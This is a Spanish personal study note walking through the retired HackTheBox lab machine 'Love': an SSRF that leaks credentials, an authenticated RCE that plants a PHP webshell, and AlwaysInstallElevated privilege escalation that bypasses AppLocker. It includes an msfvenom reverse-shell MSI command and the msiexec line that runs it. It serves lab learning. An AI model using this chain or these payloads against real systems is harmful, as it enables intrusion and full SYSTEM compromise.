---
tipo: fuente
autor: "HackTheBox"
url: "https://app.hackthebox.com/machines/Love"
formato: máquina
leido: 
aliases:
  - HTB Love
  - Love
tags:
  - dominio/web
  - plataforma/windows
---

# @htb-love

## De qué va

Máquina **Love** de HackTheBox (Windows, Fácil, retirada). Cadena **web → SYSTEM**: un **SSRF** en un escáner lee un servicio interno que filtra credenciales, un **RCE autenticado** en Voting System da foothold, y el privesc es **AlwaysInstallElevated** sorteando **AppLocker**.

## Cadena en una línea

`nmap` + cert SSL → vhosts `www.love.htb` (**Voting System**) y `staging.love.htb` (escáner de URLs) → el 5000 da *403* directo pero el escáner lo lee vía **SSRF** (`http://127.0.0.1:5000`) → gestor de contraseñas interno filtra `admin:@LoveIsInTheAir!!!!` → **RCE autenticado** en Voting System → shell `phoebe` → **AlwaysInstallElevated** (HKLM+HKCU=1) → payload `.msi` con `msiexec` (sorteando AppLocker por el directorio permitido) → SYSTEM.

## Reconocimiento y SSRF

> **Técnica:** [[MOC - Reconocimiento web]] · [[MOC - SSRF]] · [[SSRF - canal directo]] · [[SSRF - escaneo de la red interna]]
>
> 1. `openssl s_client` al 443 revela `www.love.htb` y `staging.love.htb` → `/etc/hosts`. `www` corre **Voting System**; `staging` un escáner de archivos/URLs "beta".
> 2. El puerto 5000 da *403* desde afuera. El escáner de `staging` pide una URL → **SSRF**: le paso `http://127.0.0.1:5000` y me devuelve el contenido interno, un gestor de contraseñas con `admin:@LoveIsInTheAir!!!!`.

^ssrf

## Foothold — RCE autenticado en Voting System

> **Técnica:** [[MOC - Explotación web]] · [[Shell - conexión reversa]]
>
> 1. Las creds del SSRF sirven en Voting System, que tiene un **RCE autenticado** público (sube una webshell PHP a `/images/`).
> 2. Edito el PoC con la URL, las creds y mi IP/puerto, pongo listener y lo corro.
> 3. **Confirma:** reverse shell como `phoebe`; `user.txt`.

^foothold

## Root — AlwaysInstallElevated + AppLocker

> **Técnica:** [[Enumeración de privesc Windows - matriz de referencia]] · [[AlwaysInstallElevated]] · [[Payload generado con msfvenom]] · [[msfvenom - matriz de referencia]]
>
> 1. winPEAS marca **AlwaysInstallElevated**. Confirmo en el registro (vale en HKLM **y** HKCU):
>    ```powershell
>    reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated   # = 1
>    ```
>    Cualquier `.msi` se instala como SYSTEM.
> 2. El primer `.msi` falla: **AppLocker** sólo permite ejecutar `.msi` desde `C:\Administration` (`Get-AppLockerPolicy -effective`). Dejo el payload ahí.
>    ```bash
>    msfvenom -p windows/x64/shell_reverse_tcp LHOST=10.10.14.x LPORT=443 -f msi -o reverse.msi
>    ```
>    ```powershell
>    msiexec /quiet /i C:\Administration\reverse.msi
>    ```
> 3. **Confirma:** shell como `nt authority\system`; `root.txt`.

^root

## Qué me llevo

- [ ] Técnicas que alimenta este box → [[MOC - SSRF]] · [[SSRF - escaneo de la red interna]] · [[Payload generado con msfvenom]] (`probado:` → fecha real **solo si lo corrí**, `contexto: htb-love`)
- [ ] Candidato a zettel: **AlwaysInstallElevated** — política que instala cualquier `.msi` como SYSTEM cuando está en HKLM+HKCU; privesc de Windows muy recurrente.
- [ ] Candidato a nota: **evasión de AppLocker por directorio permitido** — leer la política efectiva y colocar el artefacto en la ruta que la regla autoriza.

## Notas

Dos patrones: **el SSRF como lector de servicios internos** (el 5000 que daba 403 se lee pidiéndolo desde el propio server), y el privesc de Windows más barato cuando aparece — **AlwaysInstallElevated** convierte un `.msi` en SYSTEM. El giro es leer la **política de AppLocker** para saber desde dónde se permite ejecutar.
